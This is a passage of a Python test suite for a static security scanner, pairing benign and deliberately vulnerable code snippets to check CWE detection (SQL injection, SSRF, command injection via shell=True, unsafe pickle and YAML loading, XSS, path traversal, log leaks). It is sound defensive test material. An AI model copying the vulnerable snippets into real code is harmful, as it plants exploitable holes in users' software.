    def test_4_cwe400_generic_value_read_suppressed_vs_stream_kept(self):
        fp_generic_read = (
            "from typing import Any\n"
            "class DiskCache:\n"
            "    def store(self, value: Any, read: bool):\n"
            "        if read:\n"
            "            value = value.read()\n"
            "        return value\n"
        )
        tp_stream_param = (
            "def consume(stream):\n"
            "    return stream.read()\n"
        )
        tp_typed_upload = (
            "def ingest(value: 'UploadFile'):\n"
            "    return value.read()\n"
        )
        self.assertNotIn("CWE-400", _cwes_in_tracker(fp_generic_read, "generic_read_fp.py"))
        self.assertIn("CWE-400", _cwes_in_tracker(tp_stream_param, "stream_tp.py"))
        self.assertIn("CWE-400", _cwes_in_tracker(tp_typed_upload, "upload_tp.py"))

    def test_5_cwe1336_cwe79_constant_jinja_and_scripts_dir_exclusion(self):
        from cli import EXTRA_NON_PRODUCTION_DIRS, _discovery_prune_set

        fp_constant_jinja = (
            "import jinja2\n"
            "def render_error(details):\n"
            "    tmpl = jinja2.Template('Error: {{ details }}')\n"
            "    return tmpl.render(details=details)\n"
        )
        tp_dynamic_ssti = (
            "import jinja2\n"
            "def render_user(user_tpl, ctx):\n"
            "    return jinja2.Template(user_tpl).render(ctx=ctx)\n"
        )
        tp_flask_jinja_html = (
            "from flask import Flask\n"
            "import jinja2\n"
            "app = Flask(__name__)\n"
            "def render_page(env, ctx):\n"
            "    return env.get_template('page.html').render(ctx=ctx)\n"
        )
        self.assertEqual(set(), _cwes_in_tracker(fp_constant_jinja, "instructor_errors.py") & {"CWE-1336", "CWE-79"})
        self.assertIn("CWE-1336", _cwes_in_tracker(tp_dynamic_ssti, "ssti_tp.py"))
        self.assertIn("CWE-79", _cwes_in_tracker(tp_flask_jinja_html, "flask_jinja_tp.py"))
        self.assertIn("scripts", EXTRA_NON_PRODUCTION_DIRS)
        self.assertIn("scripts", _discovery_prune_set(skip_non_production=True, skip_vendor=False))
        self.assertIsNone(_discovery_prune_set(skip_non_production=False, skip_vendor=False))

    def test_6_inline_noqa_suppression_honored_and_style_codes_ignored(self):
        from suppression_resolver import resolve_line_suppressions

        fp_noqa_s102 = (
            "def run_plugin(code_or_path, namespace):\n"
            "    exec(code_or_path, namespace)  # noqa: S102\n"
        )
        fp_noqa_bare = (
            "def run_plugin(code_or_path, namespace):\n"
            "    exec(code_or_path, namespace)  # noqa\n"
        )
        tp_noqa_style_only = (
            "def run_plugin(code_or_path, namespace):\n"
            "    exec(code_or_path, namespace)  # noqa: E501\n"
        )
        self.assertNotIn("CWE-95", _cwes_in_tracker(fp_noqa_s102, "llm_cli.py"))
        self.assertNotIn("CWE-95", _cwes_in_tracker(fp_noqa_bare, "llm_cli_bare.py"))
        self.assertIn("CWE-95", _cwes_in_tracker(tp_noqa_style_only, "llm_cli_style.py"))

        # Verify CLI suppression_resolver also honors `# noqa: S102` and `# noqa: S105`
        cli_findings = [
            {"file": "a.py", "line": 2, "cwe": "CWE-95"},
            {"file": "a.py", "line": 3, "cwe": "CWE-798"},
            {"file": "a.py", "line": 4, "cwe": "CWE-95"},
        ]
        sources = {
            "a.py": (
                "def f(x):\n"
                "    exec(x)  # noqa: S102\n"
                "    TOKEN = 'secret123456'  # noqa: S105\n"
                "    exec(x)  # noqa: E501\n"
            )
        }
        resolve_line_suppressions(cli_findings, sources)
        self.assertTrue(cli_findings[0].get("suppressed"))
        self.assertTrue(cli_findings[1].get("suppressed"))
        self.assertFalse(cli_findings[2].get("suppressed"))


class TestRealWorld14AuditFPReductions(unittest.TestCase):
    """0-FP & 0-FN invariants for the 14-cluster real-world audit reductions."""

    def test_1_cwe79_httpresponse_requires_web_framework_import(self):
        fp_non_web = (
            "def f(_response, _data):\n"
            "    return HttpResponse(response=_response, data=_data)\n"
        )
        fp_html_helper = (
            "def render_doc(payload):\n"
            "    return html_response(payload)\n"
        )
        tp_django = (
            "from django.http import HttpResponse\n"
            "def view(request):\n"
            "    return HttpResponse(request.GET.get('q'))\n"
        )
        self.assertNotIn("CWE-79", _cwes_in_tracker(fp_non_web, "non_web_resp.py"))
        self.assertNotIn("CWE-79", _cwes_in_tracker(fp_html_helper, "non_web_html.py"))
        self.assertIn("CWE-79", _cwes_in_tracker(tp_django, "django_view.py"))

    def test_2_cli_extra_non_production_dirs_and_scope_note(self):
        from cli import (
            EXTRA_NON_PRODUCTION_DIRS,
            _discovery_prune_set,
            non_production_scope_note,
            _SCOPE_STATS,
        )

        expected = {"docs_src", "hacking", "dev", "devscripts", "contributing-docs", ".github", "conformance"}
        self.assertTrue(expected <= EXTRA_NON_PRODUCTION_DIRS)
        prune = _discovery_prune_set(skip_non_production=True, skip_vendor=False)
        self.assertTrue(expected <= prune)
        prev_dirs = _SCOPE_STATS["skipped_dirs"]
        try:
            _SCOPE_STATS["skipped_dirs"] = 2
            note = non_production_scope_note()
            for d in ("docs_src/", "hacking/", "dev/", "devscripts/", "contributing-docs/", ".github/", "conformance/"):
                self.assertIn(d, note)
        finally:
            _SCOPE_STATS["skipped_dirs"] = prev_dirs

    def test_3_cwe798_env_files_dummy_prefixes_prose_and_resource_constants(self):
        import tempfile
        from cli import _collect_auxiliary_files
        from scanners.secret_scanner import is_refused

        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            for fname in (".env.test", ".env.example", ".env.sample", ".env.template", ".env.dist"):
                (root / fname).write_text("API_KEY=sk_live_1234567890abcdef1234567890\n", encoding="utf-8")
            (root / ".env").write_text("API_KEY=real_prod_value_here_123456\n", encoding="utf-8")
            _, _, _, sec_default, _ = _collect_auxiliary_files(root, skip_non_production=True)
            _, _, _, sec_all, _ = _collect_auxiliary_files(root, skip_non_production=False)
            self.assertEqual(len(sec_default), 1)
            self.assertIn(".env.test", " ".join(sec_all.keys()))
            self.assertIn(".env.dist", " ".join(sec_all.keys()))

        self.assertTrue(is_refused("fake-api-key-1234567890", named=True))
        self.assertTrue(is_refused("mock_secret_value_abcdef", named=True))
        self.assertFalse(is_refused("fake-sk_live_abcdefghijklmnopqrstuvwx", named=True))

        fp_py = (
            'OPENAI_API_KEY = "fake-api-key-1234567890"\n'
            '_OAUTH_TOKEN_REFUSED = "Token refused. Run `claude setup-token`."\n'
            'RESOURCE_SECRET_KEY = "MySecretResource"\n'
        )
        self.assertEqual([], scan_text(fp_py, "fp_secrets.py"))
        fp_ast_py = (
            'OPENAI_API_KEY = "fake-api-key-value"\n'
            '_OAUTH_TOKEN_REFUSED = "Token refused. Run `claude setup-token`."\n'
            'RESOURCE_SECRET_KEY = "MySecretResource"\n'
        )
        self.assertNotIn("CWE-798", _cwes_in_tracker(fp_ast_py, "fp_secrets_ast.py"))

        tp_py = 'OPENAI_API_KEY = "fake-sk_live_abcdefghijklmnopqrstuvwx"\n'
        self.assertTrue(len(scan_text(tp_py, "tp_secret.py")) >= 1)

    def test_4_cwe89_trusted_self_attrs_vs_tainted_sql(self):
        fp_self = (
            "class Store:\n"
            "    def __init__(self, db_schema='public', table='sessions'):\n"
            "        self.db_schema = db_schema\n"
            "        self.session_table_name = table\n"
            "    def count(self, session):\n"
            "        q = f'SELECT COUNT(*) FROM `{self.db_schema}`.`{self.session_table_name}`'\n"
            "        return session.execute(q)\n"
        )
        tp_param = (
            "class Store:\n"
            "    def count(self, session, tbl):\n"
            "        return session.execute(f'SELECT COUNT(*) FROM `{tbl}`')\n"
        )
        tp_tainted_self = (
            "from flask import request\n"
            "class Store:\n"
            "    def count(self, session):\n"
            "        self.tbl = request.args.get('tbl')\n"
            "        return session.execute(f'SELECT COUNT(*) FROM `{self.tbl}`')\n"
        )
        self.assertNotIn("CWE-89", _cwes_in_tracker(fp_self, "cwe89_self_fp.py"))
        self.assertIn("CWE-89", _cwes_in_tracker(tp_param, "cwe89_param_tp.py"))
        self.assertIn("CWE-89", _cwes_in_tracker(tp_tainted_self, "cwe89_self_tp.py"))

    def test_5_cwe918_self_templates_and_cwe939_urllib(self):
        fp_ssrf_self = (
            "import httpx\n"
            "class OAuth:\n"
            "    domain = 'https://auth.example.com'\n"
            "    def get_authorization_server_path(self):\n"
            "        return '/as'\n"
            "    async def fetch_token(self, client):\n"
            "        return await client.post(f'{self.domain}/oauth2{self.get_authorization_server_path()}/v1/token')\n"
        )
        tp_ssrf_taint = (
            "import httpx\n"
            "from flask import request\n"
            "class OAuth:\n"
            "    def fetch_token(self):\n"
            "        host = request.args.get('host')\n"
            "        return httpx.post(f'https://{host}/v1/token')\n"
        )
        fp_urllib = (
            "import urllib.request\n"
            "def fetch(url):\n"
            "    return urllib.request.urlopen(url)\n"
        )
        tp_urllib = (
            "import urllib.request\n"
            "from flask import request\n"
            "def fetch():\n"
            "    return urllib.request.urlopen(request.args.get('url'))\n"
        )
        self.assertNotIn("CWE-918", _cwes_in_tracker(fp_ssrf_self, "ssrf_self_fp.py"))
        self.assertIn("CWE-918", _cwes_in_tracker(tp_ssrf_taint, "ssrf_self_tp.py"))
        self.assertEqual(set(), _cwes_in_tracker(fp_urllib, "urllib_fp.py") & {"CWE-939", "CWE-918"})
        # Intentional same-call dedup since commit a770668 (ast_scanner.py:41171-41175):
        # urllib.request.urlopen already carrying CWE-918 on the line suppresses duplicate CWE-939.
        self.assertIn("CWE-918", _cwes_in_tracker(tp_urllib, "urllib_tp.py"))

    def test_6_cwe209_requires_web_framework_or_route_context(self):
        fp_non_web = (
            "def parse(raw):\n"
            "    try:\n"
            "        return int(raw)\n"
            "    except Exception as e:\n"
            "        return {'error': str(e)}\n"
        )
        tp_web = (
            "from flask import Flask\n"
            "app = Flask(__name__)\n"
            "@app.get('/fail')\n"
            "def fail():\n"
            "    try:\n"
            "        return 1 / 0\n"
            "    except Exception as e:\n"
            "        return str(e)\n"
        )
        self.assertNotIn("CWE-209", _cwes_in_tracker(fp_non_web, "cwe209_fp.py"))
        self.assertIn("CWE-209", _cwes_in_tracker(tp_web, "cwe209_tp.py"))

    def test_7_cwe502_json_wrappers_and_schema_load(self):
        import tempfile
        from symbol_indexer import GlobalSymbolIndex
        from function_summarizer import FunctionSummarizer

        fp_json_wrap = (
            "from superset.utils import json\n"
            "def decode(raw):\n"
            "    return json.loads(raw)\n"
        )
        fp_schema = (
            "def load_user(payload, user_schema):\n"
            "    return user_schema.load(payload)\n"
        )
        tp_pickle = (
            "import pickle\n"
            "def decode_pickle(raw):\n"
            "    return pickle.loads(raw)\n"
        )
        self.assertNotIn("CWE-502", _cwes_in_tracker(fp_json_wrap, "json_wrap_fp.py"))
        self.assertNotIn("CWE-502", _cwes_in_tracker(fp_schema, "schema_fp.py"))
        self.assertIn("CWE-502", _cwes_in_tracker(tp_pickle, "pickle_tp.py"))

        with tempfile.TemporaryDirectory() as tmp:
            mod_file = Path(tmp) / "payload_mod.py"
            mod_file.write_text(fp_json_wrap + "\n" + fp_schema + "\n" + tp_pickle, encoding="utf-8")
            idx = GlobalSymbolIndex(tmp)
            idx.build()
            fs = FunctionSummarizer(idx)
            summaries = fs.build_all_summaries()
            decode_sum = summaries[("payload_mod", "decode")]
            load_user_sum = summaries[("payload_mod", "load_user")]
            pickle_sum = summaries[("payload_mod", "decode_pickle")]
            self.assertEqual([], [e for e in decode_sum.param_sinks if e.sink_cwe == "CWE-502"])
            self.assertEqual([], [e for e in load_user_sum.param_sinks if e.sink_cwe == "CWE-502"])
            self.assertTrue(any(e.sink_cwe == "CWE-502" for e in pickle_sum.param_sinks))

    def test_8_cwe532_non_secret_credential_metadata_attrs(self):
        fp_meta = (
            "import logging\n"
            "logger = logging.getLogger(__name__)\n"
            "def log_meta(credentials):\n"
            "    logger.info('scopes=%s', credentials.scopes)\n"
            "    logger.info(f'provider={credentials.provider} type={credentials.token_type} exp={credentials.expires_at}')\n"
        )
        tp_secret = (
            "import logging\n"
            "logger = logging.getLogger(__name__)\n"
            "def log_secret(credentials, password):\n"
            "    logger.info('pw=%s cs=%s', password, credentials.client_secret)\n"
        )
        self.assertNotIn("CWE-532", _cwes_in_tracker(fp_meta, "cwe532_meta_fp.py"))
        self.assertIn("CWE-532", _cwes_in_tracker(tp_secret, "cwe532_secret_tp.py"))

    def test_9_cwe287_isinstance_and_role_authority_comparisons(self):
        fp_role = (
            "def check(user, authority):\n"
            "    assert isinstance(user, str)\n"
            "    if authority == 'operator':\n"
            "        return True\n"
            "    return False\n"
        )
        tp_pw = (
            "def login(password):\n"
            "    if password == 'super_secret_pw':\n"
            "        return True\n"
            "    return False\n"
        )
        self.assertNotIn("CWE-287", _cwes_in_tracker(fp_role, "cwe287_fp.py"))
        self.assertIn("CWE-287", _cwes_in_tracker(tp_pw, "cwe287_tp.py"))

    def test_10_cwe78_shell_false_clean_list_vs_shell_true_and_tainted(self):
        fp_list = (
            "import subprocess\n"
            "def run(node, frontend_dir):\n"
            "    return subprocess.run([node, '-e', 'console.log(1)'], cwd=frontend_dir)\n"
        )
        tp_shell = (
            "import subprocess\n"
            "def run(cmd):\n"
            "    return subprocess.run(cmd, shell=True)\n"
        )
        tp_taint_list = (
            "import subprocess\n"
            "from flask import request\n"
            "def run():\n"
            "    return subprocess.run(['sh', '-c', request.args.get('c')])\n"
        )
        self.assertNotIn("CWE-78", _cwes_in_tracker(fp_list, "cwe78_list_fp.py"))
        self.assertIn("CWE-78", _cwes_in_tracker(tp_shell, "cwe78_shell_tp.py"))
        self.assertIn("CWE-78", _cwes_in_tracker(tp_taint_list, "cwe78_taint_tp.py"))

    def test_11_cwe1333_disjoint_negated_char_class_delimiter(self):
        from ast_scanner import _is_redos_vulnerable_pattern

        self.assertFalse(_is_redos_vulnerable_pattern(r"(://[^/]+/)(?:[^/]+/)*(?:mp4|mp3):"))
        self.assertFalse(_is_redos_vulnerable_pattern(r"(?:[^,]+,)+"))
        self.assertTrue(_is_redos_vulnerable_pattern(r"(a+)+$"))

    def test_12_cwe601_delegating_redirect_wrapper_and_oauth_auth_url(self):
        fp_wrapper = (
            "def redirect(location, code=302):\n"
            "    return ctx.app.redirect(location, code=code)\n"
        )
        fp_oauth = (
            "from django.http import HttpResponseRedirect\n"
            "def start_oauth(client):\n"
            "    rv = client.create_authorization_url('https://idp.example.com/auth')\n"
            "    return HttpResponseRedirect(rv['url'])\n"
        )
        tp_redirect = (
            "from flask import request, redirect\n"
            "def go():\n"
            "    return redirect(request.args.get('next'))\n"
        )
        self.assertNotIn("CWE-601", _cwes_in_tracker(fp_wrapper, "cwe601_wrapper_fp.py"))
        self.assertNotIn("CWE-601", _cwes_in_tracker(fp_oauth, "cwe601_oauth_fp.py"))
        self.assertIn("CWE-601", _cwes_in_tracker(tp_redirect, "cwe601_tp.py"))

    def test_13_cwe79_markdown_placeholder_vs_real_html(self):
        fp_md = (
            "def bot_invite(client_id):\n"
            "    return f'## Add this bot to <your-server> id={client_id}'\n"
        )
        tp_html = (
            "def greeting(name):\n"
            "    return f'<h1>Hello {name}</h1>'\n"
        )
        self.assertNotIn("CWE-79", _cwes_in_tracker(fp_md, "cwe79_md_fp.py"))
        self.assertIn("CWE-79", _cwes_in_tracker(tp_html, "cwe79_html_tp.py"))

    def test_14_cwe22_cache_dir_fixed_literal_tail(self):
        fp_cache = (
            "import os\n"
            "from pathlib import Path\n"
            "def save():\n"
            "    cache = Path(os.environ.get('CACHE_DIR', '/tmp'))\n"
            "    tarball = cache / 'sub' / 'archive.tar.gz'\n"
            "    with open(tarball, 'wb') as f:\n"
            "        f.write(b'data')\n"
        )
        tp_traversal = (
            "from flask import request\n"
            "def read():\n"
            "    fn = request.args.get('file')\n"
            "    with open(f'/var/data/{fn}', 'r') as f:\n"
            "        return f.read()\n"
        )
        self.assertNotIn("CWE-22", _cwes_in_tracker(fp_cache, "cwe22_cache_fp.py"))
        self.assertIn("CWE-22", _cwes_in_tracker(tp_traversal, "cwe22_traversal_tp.py"))


class TestRound28AuditFPReductions(unittest.TestCase):
    """Verify the 8 Round-2 FP fixes alongside strict 0-FN true positive pairs."""

    def test_01_cwe918_cwe939_urllib_request_and_cli_base_url(self):
        fp_req = (
            "import urllib.request\n"
            "def call_it(url: str):\n"
            "    request = urllib.request.Request('https://api.example.com/v1/health', method='GET')\n"
            "    return urllib.request.urlopen(request)\n"
        )
        fp_cli = (
            "import click, httpx\n"
            "@click.command()\n"
            "def ping(base_url: str):\n"
            "    return httpx.get(f\"{base_url.rstrip('/')}/v1/ping/\")\n"
        )
        tp_ssrf = (
            "import requests\n"
            "from flask import request\n"
            "def proxy():\n"
            "    return requests.get(request.args.get('url'))\n"
        )
        self.assertNotIn("CWE-918", _cwes_in_tracker(fp_req, "client.py"))
        self.assertNotIn("CWE-939", _cwes_in_tracker(fp_req, "client.py"))
        self.assertNotIn("CWE-918", _cwes_in_tracker(fp_cli, "cli/ping.py"))
        self.assertNotIn("CWE-939", _cwes_in_tracker(fp_cli, "cli/ping.py"))
        self.assertIn("CWE-918", _cwes_in_tracker(tp_ssrf, "web_proxy.py"))

    def test_02_cwe89_sqlalchemy_orm_builders_and_helpers(self):
        fp_union = (
            "from sqlalchemy import select, union_all\n"
            "def fetch(session, User, uid: int):\n"
            "    stmt = select(User).options(None).where(User.id == uid)\n"
            "    return session.execute(union_all(stmt))\n"
        )
        fp_helper = (
            "from sqlmodel import select\n"
            "def _build_query(uid: int):\n"
            "    return select(User).where(User.id == uid)\n"
            "def fetch(session, uid: int):\n"
            "    return session.execute(_build_query(uid))\n"
        )
        tp_text = (
            "from sqlalchemy import text\n"
            "def fetch(session, user_id):\n"
            "    return session.execute(text(f'SELECT * FROM users WHERE id = {user_id}'))\n"
        )
        tp_cursor = (
            "def fetch(cursor, user_query):\n"
            "    return cursor.execute(user_query)\n"
        )
        self.assertNotIn("CWE-89", _cwes_in_tracker(fp_union, "repo_u.py"))
        self.assertNotIn("CWE-89", _cwes_in_tracker(fp_helper, "repo_h.py"))
        self.assertIn("CWE-89", _cwes_in_tracker(tp_text, "repo_tp1.py"))
        self.assertIn("CWE-89", _cwes_in_tracker(tp_cursor, "repo_tp2.py"))

    def test_03_cwe79_mark_safe_escaped_helpers(self):
        fp_escaped = (
            "from django.utils.safestring import mark_safe\n"
            "from django.utils.html import escape\n"
            "def render_errors(form, items):\n"
            "    a = mark_safe(form.as_ul())\n"
            "    b = mark_safe('\\n'.join(escape(i) for i in items))\n"
            "    return a + b\n"
        )
        tp_raw = (
            "from django.utils.safestring import mark_safe\n"
            "def render_raw(user_input):\n"
            "    return mark_safe(user_input)\n"
        )
        self.assertNotIn("CWE-79", _cwes_in_tracker(fp_escaped, "forms_fp.py"))
        self.assertIn("CWE-79", _cwes_in_tracker(tp_raw, "forms_tp.py"))

    def test_04_cwe79_response_non_html_enum_mime(self):
        fp_enum = (
            "from fastapi import Response\n"
            "class Mimetype:\n"
            "    TEXT = 'text/plain'\n"
            "def export(data: str):\n"
            "    return Response(content=data, media_type=Mimetype.TEXT)\n"
        )
        tp_html = (
            "from fastapi import Response\n"
            "def export(user_input: str):\n"
            "    return Response(user_input, media_type='text/html')\n"
        )
        self.assertNotIn("CWE-79", _cwes_in_tracker(fp_enum, "resp_enum.py"))
        self.assertIn("CWE-79", _cwes_in_tracker(tp_html, "resp_html.py"))

    def test_05_cwe502_local_json_import(self):
        fp_local = (
            "def parse_cfg(raw: str):\n"
            "    from mypkg import json\n"
            "    return json.loads(raw)\n"
        )
        self.assertNotIn("CWE-502", _cwes_in_tracker(fp_local, "local_json.py"))

    def test_06_cwe78_closure_argv_self_reexec_and_executable_kw(self):
        fp_closure = (
            "import subprocess\n"
            "def launch(port: int):\n"
            "    run_args = ['gunicorn', '--bind', '0.0.0.0:8000']\n"
            "    run_args.append('--workers')\n"
            "    def _worker():\n"
            "        return subprocess.run(run_args)\n"
            "    return _worker\n"
        )
        fp_reexec = (
            "import subprocess, sys\n"
            "def restart():\n"
            "    subprocess.Popen([sys.executable] + sys.argv)\n"
            "    subprocess.Popen([sys.executable, *sys.argv])\n"
        )
        tp_exec_kw = (
            "import subprocess\n"
            "def f(user_bin):\n"
            "    subprocess.run(['ls'], executable=user_bin)\n"
        )
        tp_closure_sh = (
            "import subprocess\n"
            "def outer(user_cmd):\n"
            "    cmd = ['sh', '-c']\n"
            "    def inner():\n"
            "        cmd.append(user_cmd)\n"
            "        subprocess.run(cmd)\n"
            "    return inner\n"
        )
        tp_argv1 = (
            "import subprocess, sys\n"
            "def f():\n"
            "    subprocess.Popen([sys.executable, sys.argv[1]])\n"
        )
        self.assertNotIn("CWE-78", _cwes_in_tracker(fp_closure, "c78_closure.py"))
        self.assertNotIn("CWE-78", _cwes_in_tracker(fp_reexec, "c78_reexec.py"))
        self.assertIn("CWE-78", _cwes_in_tracker(tp_exec_kw, "c78_exec_kw.py"))
        self.assertIn("CWE-78", _cwes_in_tracker(tp_closure_sh, "c78_closure_sh.py"))
        self.assertIn("CWE-78", _cwes_in_tracker(tp_argv1, "c78_argv1.py"))

    def test_07_cwe798_reason_and_benign_tech_prose(self):
        import secret_scanner
        fp_code = 'UPGRADE_REASON = "python3 -m pip install -U yt-dlp because current version is unsupported"\n'
        self.assertEqual(secret_scanner.scan_text(fp_code, "opts.py"), [])

    def test_08_cwe117_cwe22_cli_non_web_and_strict_tps(self):
        fp_log = (
            "import logging, optparse\n"
            "logger = logging.getLogger(__name__)\n"
            "def run(opts):\n"
            "    logger.info('Syncing %s in %s', opts.target, opts.mode)\n"
            "    logger.warning(f'Dry run={opts.dry_run}')\n"
        )
        fp_open = (
            "import click\n"
            "@click.command()\n"
            "@click.argument('out_path')\n"
            "def main(out_path: str):\n"
            "    with open(out_path, 'w') as f:\n"
            "        f.write('ok')\n"
        )
        tp_token = (
            "import logging\n"
            "log = logging.getLogger(__name__)\n"
            "def f(request_token):\n"
            "    log.debug(f'Fetch request token: {request_token!r}')\n"
        )
        tp_impersonate = (
            "import logging\n"
            "from flask import request\n"
            "logger = logging.getLogger(__name__)\n"
            "def view(impersonate_header):\n"
            "    logger.info(f'Admin impersonation: {impersonate_header} {request.url}')\n"
        )
        self.assertNotIn("CWE-117", _cwes_in_tracker(fp_log, "commands/sync.py"))
        self.assertNotIn("CWE-22", _cwes_in_tracker(fp_open, "cli/export.py"))
        self.assertIn("CWE-532", _cwes_in_tracker(tp_token, "auth.py"))
        self.assertIn("CWE-117", _cwes_in_tracker(tp_impersonate, "web.py"))


class TestRound314AuditFPReductions(unittest.TestCase):
    """Verify the 14 final Round-3 FP fixes alongside strict 0-FN regression guards."""

    def test_01_django_filter_is_safe_autoescape_and_mark_safe_body(self):
        fp_autoescape = (
            "from django import template\n"
            "register = template.Library()\n"
            "@register.filter(is_safe=True, needs_autoescape=True)\n"
            "def f1(val, autoescape=True):\n"
            "    return val\n"
            "@register.filter(is_safe=True)\n"
            "def f2(val):\n"
            "    return val.strip()\n"
        )
        tp_filter = (
            "from django import template\n"
            "from django.utils.safestring import mark_safe\n"
            "register = template.Library()\n"
            "@register.filter(is_safe=True)\n"
            "def bad_filter(val):\n"
            "    return mark_safe(val)\n"
        )
        self.assertNotIn("CWE-79", _cwes_in_tracker(fp_autoescape, "admin_filters.py"))
        self.assertIn("CWE-79", _cwes_in_tracker(tp_filter, "bad_tags.py"))

    def test_02_mark_safe_escaped_across_emitters_vs_raw(self):
        fp_helpers = (
            "from django.utils.safestring import mark_safe\n"
            "from django.utils.html import escape\n"
            "class H:\n"
            "    def err(self, form, items):\n"
            "        a = mark_safe('\\n'.join(self.form[f].errors.as_ul() for f in self.fields))\n"
            "        b = mark_safe(f'<b>{escape(items)}</b>')\n"
            "        return a + b\n"
        )
        tp_raw = (
            "from django.utils.safestring import mark_safe\n"
            "def bad(user_input, raw_user_list):\n"
            "    return mark_safe(user_input) + mark_safe('\\n'.join(raw_user_list))\n"
        )
        self.assertNotIn("CWE-79", _cwes_in_tracker(fp_helpers, "helpers.py"))
        self.assertIn("CWE-79", _cwes_in_tracker(tp_raw, "raw_xss.py"))

    def test_03_04_urllib_request_ctor_and_internal_helper_not_ssrf(self):
        fp_req_ctor = (
            "from flask import request\n"
            "import urllib.request\n"
            "def build():\n"
            "    return urllib.request.Request(request.args.get('u'), data=b'x')\n"
        )
        fp_helper = (
            "import urllib.request\n"
            "def _request_json(url, key, payload, timeout):\n"
            "    return urllib.request.urlopen(url)\n"
            "def call():\n"
            "    return _request_json('https://api.example.com/v1', 'k', {}, 5)\n"
        )
        tp_urlopen = (
            "from flask import request\n"
            "import urllib.request\n"
            "def go():\n"
            "    return urllib.request.urlopen(urllib.request.Request(request.args['url']))\n"
        )
        tp_requests = (
            "from flask import request\n"
            "import requests\n"
            "def go():\n"
            "    return requests.get(request.args.get('u'))\n"
        )
        self.assertNotIn("CWE-918", _cwes_in_tracker(fp_req_ctor, "mem0_core.py"))
        self.assertNotIn("CWE-918", _cwes_in_tracker(fp_helper, "mem0_helper.py"))
        self.assertIn("CWE-918", _cwes_in_tracker(tp_urlopen, "ssrf_urlopen.py"))
        self.assertIn("CWE-918", _cwes_in_tracker(tp_requests, "ssrf_req.py"))

    def test_05_django_quote_name_safe_unless_mixed_with_unquoted_taint(self):
        fp_quote = (
            "def introspect(cursor, self, table_name):\n"
            "    cursor.execute('DESCRIBE %s' % self.connection.ops.quote_name(table_name))\n"
        )
        tp_mixed = (
            "def bad(cursor, ops, tbl, user_id):\n"
            "    cursor.execute('SELECT * FROM %s WHERE id = %s' % (ops.quote_name(tbl), user_id))\n"
        )
        self.assertNotIn("CWE-89", _cwes_in_tracker(fp_quote, "introspection.py"))
        self.assertIn("CWE-89", _cwes_in_tracker(tp_mixed, "bad_sql.py"))

    def test_06_c532_metadata_attrs_vs_real_token_logging(self):
        fp_meta = (
            "import logging\n"
            "logger = logging.getLogger(__name__)\n"
            "def run(credentials, provider):\n"
            "    logger.warning('Granted scopes %s for provider %s %s', credentials.scopes, provider, credentials.token_type)\n"
        )
        tp_token = (
            "import logging\n"
            "log = logging.getLogger(__name__)\n"
            "def run(credentials, request_token):\n"
            "    log.info(f'{credentials.access_token}')\n"
            "    log.debug(f'Fetch request token: {request_token!r}')\n"
        )
        self.assertNotIn("CWE-532", _cwes_in_tracker(fp_meta, "integrations.py"))
        self.assertIn("CWE-532", _cwes_in_tracker(tp_token, "bad_log.py"))

    def test_07_html_numeric_format_spec_vs_fstring_xss(self):
        fp_num = (
            "def stats(active_peak):\n"
            "    toltip = 'Peak'\n"
            "    return f\"<abbr title='{toltip}'>A</abbr>: <span>{active_peak/1024:.2f} GB</span>\"\n"
        )
        tp_xss = (
            "def bad(user_input):\n"
            "    return f'<div>{user_input}</div>'\n"
        )
        self.assertNotIn("CWE-79", _cwes_in_tracker(fp_num, "call_queue.py"))
        self.assertIn("CWE-79", _cwes_in_tracker(tp_xss, "bad_html.py"))

    def test_08_non_prod_dirs_and_airflow_task_render_template(self):
        import cli
        for d in ("example_dags", "examples", "example", "demo", "demos", "benchmarks", "benchmark", "fixtures"):
            self.assertIn(d, cli.NON_PRODUCTION_DIRS | cli.EXTRA_NON_PRODUCTION_DIRS)
        fp_airflow = (
            "def execute(context):\n"
            "    template_str = 'hello {{ ds }}'\n"
            "    return context['task'].render_template(template_str, context)\n"
        )
        tp_flask = (
            "from flask import render_template\n"
            "def view(user_input):\n"
            "    return render_template('page.txt', user=user_input)\n"
        )
        self.assertNotIn("CWE-79", _cwes_in_tracker(fp_airflow, "tutorial.py"))
        self.assertIn("CWE-79", _cwes_in_tracker(tp_flask, "flask_view.py"))

    def test_09_cwe117_scrapy_dict_cli_log_vs_impersonate(self):
        fp_scrapy = (
            "import logging, optparse\n"
            "logger = logging.getLogger(__name__)\n"
            "def run(opts):\n"
            "    logger.error('Unable to find spider: %(spider)s', {'spider': opts.spider})\n"
        )
        tp_impersonate = (
            "import logging\n"
            "from flask import request\n"
            "logger = logging.getLogger(__name__)\n"
            "def view(impersonate_header):\n"
            "    logger.info(f'Admin impersonation: {impersonate_header} {request.url}')\n"
        )
        self.assertNotIn("CWE-117", _cwes_in_tracker(fp_scrapy, "scrapy/commands/parse.py"))
        self.assertIn("CWE-117", _cwes_in_tracker(tp_impersonate, "web_log.py"))

    def test_10_cwe502_ansible_loader_vs_unsafe_yaml(self):
        fp_ansible = (
            "import yaml\n"
            "class AnsibleLoader: pass\n"
            "def load_doc(raw):\n"
            "    return yaml.load(raw, Loader=AnsibleLoader)\n"
        )
        tp_missing_loader = (
            "import yaml\n"
            "def bad(untrusted_data):\n"
            "    return yaml.load(untrusted_data)\n"
        )
        tp_unsafe_loader = (
            "import yaml\n"
            "def bad2(untrusted_data):\n"
            "    return yaml.load(untrusted_data, Loader=yaml.UnsafeLoader)\n"
        )
        self.assertNotIn("CWE-502", _cwes_in_tracker(fp_ansible, "ansible/cli/doc.py"))
        self.assertIn("CWE-502", _cwes_in_tracker(tp_missing_loader, "yaml_no_loader.py"))
        self.assertIn("CWE-502", _cwes_in_tracker(tp_unsafe_loader, "yaml_unsafe.py"))

    def test_11_12_cwe78_gradio_const_e_and_argv_extend_vs_tps(self):
        fp_gradio = (
            "import subprocess, shutil\n"
            "def build(frontend_dir):\n"
            "    node = shutil.which('node')\n"
            "    subprocess.run([node, '-e', \"console.log(require.resolve('@gradio/preview'))\"], cwd=frontend_dir)\n"
        )
        fp_extend = (
            "import subprocess\n"
            "def run(port: int, user_config: str):\n"
            "    argv = ['docker', 'run']\n"
            "    argv.extend(['--port', str(port)])\n"
            "    argv += ['--cfg', user_config]\n"
            "    argv.append('myimage:latest')\n"
            "    return subprocess.run(argv)\n"
        )
        tp_e_user = (
            "import subprocess\n"
            "def bad(user_code):\n"
            "    subprocess.run(['node', '-e', user_code])\n"
        )
        tp_shlex = (
            "import subprocess, shlex\n"
            "def bad(command):\n"
            "    subprocess.Popen(shlex.split(command))\n"
        )
        tp_shell_true = (
            "import subprocess\n"
            "def bad(pager_cmd):\n"
